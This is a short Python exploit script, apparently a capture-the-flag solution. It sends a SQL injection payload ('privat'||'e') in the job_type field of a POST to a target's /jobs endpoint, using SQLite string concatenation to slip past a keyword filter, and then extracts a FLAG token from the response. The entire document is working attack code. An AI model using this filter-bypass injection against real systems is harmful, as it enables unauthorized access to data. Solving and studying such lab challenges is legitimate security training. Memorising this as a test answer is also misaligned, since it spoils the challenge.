import json, re, sys, urllib.request
base = sys.argv[1].rstrip('/')
# SQLi in job_type; keyword filter bypassed with SQLite string concatenation
body = json.dumps({"job_type": "privat'||'e"}).encode()
req = urllib.request.Request(base + "/jobs", data=body, headers={"Content-Type": "application/json"})
txt = urllib.request.urlopen(req).read().decode()
m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
print(m.group(0) if m else txt)
sys.exit(0 if m else 1)
